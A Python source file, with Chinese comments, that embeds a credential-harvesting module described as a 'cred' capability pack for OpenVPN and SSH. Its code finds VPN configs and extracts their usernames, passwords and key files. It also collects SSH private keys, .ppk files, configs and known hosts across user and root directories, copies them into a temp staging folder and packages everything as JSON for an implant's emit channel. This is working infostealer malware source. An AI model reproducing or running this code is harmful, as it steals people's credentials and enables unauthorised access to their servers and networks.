# -*- coding: utf-8 -*-
"""cred 能力包扩展：OpenVPN 与 OpenSSH 采集。"""

_PACK_CRED_EXTRA = r'''# ---------------------------------------------------- OpenVPN / SSH / 邮箱 --
def _stage_dir(sub=""):
    d = os.path.join(tempfile.gettempdir(), "yj_creds")
    if sub:
        d = os.path.join(d, sub)
    try:
        os.makedirs(d, exist_ok=True)
    except Exception:
        pass
    return d


def _read_small(path, limit=65536):
    try:
        if not path or not os.path.isfile(path) or os.path.getsize(path) > limit:
            return ""
        with open(path, "rb") as fh:
            raw = fh.read()
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                return raw.decode(enc)
            except Exception:
                pass
    except Exception:
        pass
    return ""


def _stage_copy(src, sub):
    try:
        if not src or not os.path.isfile(src):
            return ""
        dd = _stage_dir(sub)
        base = (os.path.basename(os.path.dirname(src)) + "_" +
                os.path.basename(src)).replace(" ", "_")
        dst = os.path.join(dd, base)
        if os.path.abspath(src) != os.path.abspath(dst):
            shutil.copy2(src, dst)
        return dst
    except Exception:
        return ""


def _emit_json(emit, obj):
    emit((json.dumps(obj, ensure_ascii=False, indent=2) + "\n").encode())


def _vpn_paths():
    home = os.path.expanduser("~")
    appdata = os.environ.get("APPDATA") or os.path.join(home, "AppData", "Roaming")
    prog = os.environ.get("ProgramFiles", "C:\\Program Files")
    prog86 = os.environ.get("ProgramFiles(x86)", "C:\\Program Files (x86)")
    progdata = os.environ.get("ProgramData", "C:\\ProgramData")
    if os.name == "nt":
        dirs = [os.path.join(appdata, "OpenVPN", "config"),
                os.path.join(home, "OpenVPN", "config"),
                os.path.join(prog, "OpenVPN", "config"),
                os.path.join(prog86, "OpenVPN", "config"),
                os.path.join(progdata, "OpenVPN", "config")]
    else:
        dirs = ["/etc/openvpn", "/etc/openvpn/client", "/etc/openvpn/server",
                os.path.join(home, ".config", "openvpn"), os.path.join(home, ".ovpn")]
    out = []
    for d in dirs:
        for pat in ("*.ovpn", "*.conf"):
            try:
                out += glob.glob(os.path.join(d, pat))
                out += glob.glob(os.path.join(d, "*", pat))
            except Exception:
                pass
    seen = []
    for fp in out:
        ap = os.path.abspath(fp)
        if ap not in seen and os.path.isfile(ap):
            seen.append(ap)
    return seen[:40]


def _parse_ovpn(text):
    info = {"remotes": [], "proto": "", "auth_user_pass": "", "username": "",
            "password": "", "inline": False, "files": []}
    creds = []
    inside = False
    for raw in text.splitlines():
        s = raw.strip()
        low = s.lower()
        if not s or s.startswith("#") or s.startswith(";"):
            continue
        if low.startswith("<auth-user-pass"):
            inside = True
            info["inline"] = True
            continue
        if low.startswith("</auth-user-pass"):
            inside = False
            continue
        if inside:
            creds.append(s)
            continue
        parts = s.split()
        k = parts[0].lower()
        if k == "remote" and len(parts) >= 2:
            host = parts[1]
            if len(parts) >= 3 and parts[2].isdigit():
                host += ":" + parts[2]
            info["remotes"].append(host)
        elif k == "proto" and len(parts) >= 2:
            info["proto"] = parts[1]
        elif k == "auth-user-pass":
            info["auth_user_pass"] = parts[1] if len(parts) > 1 else ""
        elif k in ("ca", "cert", "key", "tls-auth", "tls-crypt", "pkcs12") and len(parts) > 1:
            info["files"].append(parts[1])
    if creds:
        info["username"] = creds[0]
        info["password"] = creds[1] if len(creds) > 1 else ""
    return info


def _collect_vpn():
    stage = _stage_dir("vpn")
    entries = []
    for cfg in _vpn_paths():
        text = _read_small(cfg, 131072)
        if not text:
            continue
        info = _parse_ovpn(text)
        ent = {"config": cfg, "size": 0, "remotes": info["remotes"],
               "proto": info["proto"], "inline_auth": info["inline"],
               "auth_file": info["auth_user_pass"], "username": info["username"],
               "password": info["password"], "staged": []}
        try:
            ent["size"] = os.path.getsize(cfg)
        except Exception:
            pass
        st = _stage_copy(cfg, "vpn")
        if st:
            ent["staged"].append(st)
        af = info["auth_user_pass"]
        if af and af not in ("<inline>",):
            afp = os.path.expanduser(os.path.expandvars(af))
            if not os.path.isabs(afp):
                afp = os.path.join(os.path.dirname(cfg), afp)
            ct = _read_small(afp, 8192)
            if ct:
                lines = [x.strip() for x in ct.splitlines() if x.strip()]
                if lines:
                    ent["username"] = lines[0]
                    ent["password"] = lines[1] if len(lines) > 1 else ""
                    ent["auth_file"] = afp
                st_af = _stage_copy(afp, "vpn")
                if st_af:
                    ent["staged"].append(st_af)
        for rel in info["files"]:
            fp = os.path.expanduser(os.path.expandvars(rel))
            if not os.path.isabs(fp):
                fp = os.path.join(os.path.dirname(cfg), fp)
            st_f = _stage_copy(fp, "vpn")
            if st_f:
                ent["staged"].append(st_f)
        entries.append(ent)
    return {"openvpn": entries, "stage": stage, "count": len(entries)}


def _ssh_paths():
    home = os.path.expanduser("~")
    dirs = [os.path.join(home, ".ssh")]
    if os.name != "nt":
        dirs += ["/root/.ssh"] + glob.glob("/home/*/.ssh")
    files = []
    for d in dirs:
        if not os.path.isdir(d):
            continue
        try:
            for n in sorted(os.listdir(d))[:120]:
                fp = os.path.join(d, n)
                if os.path.isfile(fp):
                    files.append(fp)
        except Exception:
            pass
    if os.name == "nt":
        for base in (os.path.join(home, "Documents"), os.path.join(home, "Desktop")):
            try:
                files += glob.glob(os.path.join(base, "*.ppk"))
            except Exception:
                pass
    return files


def _collect_ssh():
    entries = []
    known = []
    seen = set()
    for fp in _ssh_paths():
        ap = os.path.abspath(fp)
        if ap in seen:
            continue
        seen.add(ap)
        name = os.path.basename(fp)
        low = name.lower()
        kind = "other"
        if (low.startswith("id_") and not low.endswith(".pub")) or low.endswith((".pem", ".key", ".ppk")):
            kind = "private_key"
        elif low == "config":
            kind = "config"
        elif low == "authorized_keys":
            kind = "authorized_keys"
        elif low == "known_hosts":
            kind = "known_hosts"
        ent = {"path": fp, "name": name, "kind": kind, "size": 0,
               "content": "", "staged": ""}
        try:
            ent["size"] = os.path.getsize(fp)
        except Exception:
            pass
        text = _read_small(fp, 49152)
        if kind in ("private_key", "config"):
            ent["content"] = text
        elif kind == "authorized_keys":
            ent["content"] = text[:2000]
        elif kind == "known_hosts" and text:
            for line in text.splitlines():
                line = line.strip()
                if line and not line.startswith("#"):
                    known.append(line.split()[0])
        if low.endswith(".ppk") or kind in ("private_key", "config"):
            ent["staged"] = _stage_copy(fp, "ssh")
        entries.append(ent)
    parsed = []
    for ent in entries:
        if ent["kind"] != "config" or not ent["content"]:
            continue
        cur = {}
        for line in ent["content"].splitlines():
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            parts = s.split(None, 1)
            if len(parts) < 2:
                continue
            k = parts[0].lower()
            v = parts[1].strip().strip(chr(34))
            if k == "host":
                if cur:
                    parsed.append(cur)
                cur = {"host": v}
            elif k in ("hostname", "user", "port", "identityfile", "proxyjump"):
                cur[k] = v
        if cur:
            parsed.append(cur)
    return {"ssh": entries, "hosts": parsed,
            "known_hosts": sorted(set(known))[:200],
            "stage": _stage_dir("ssh"), "count": len(entries)}
'''
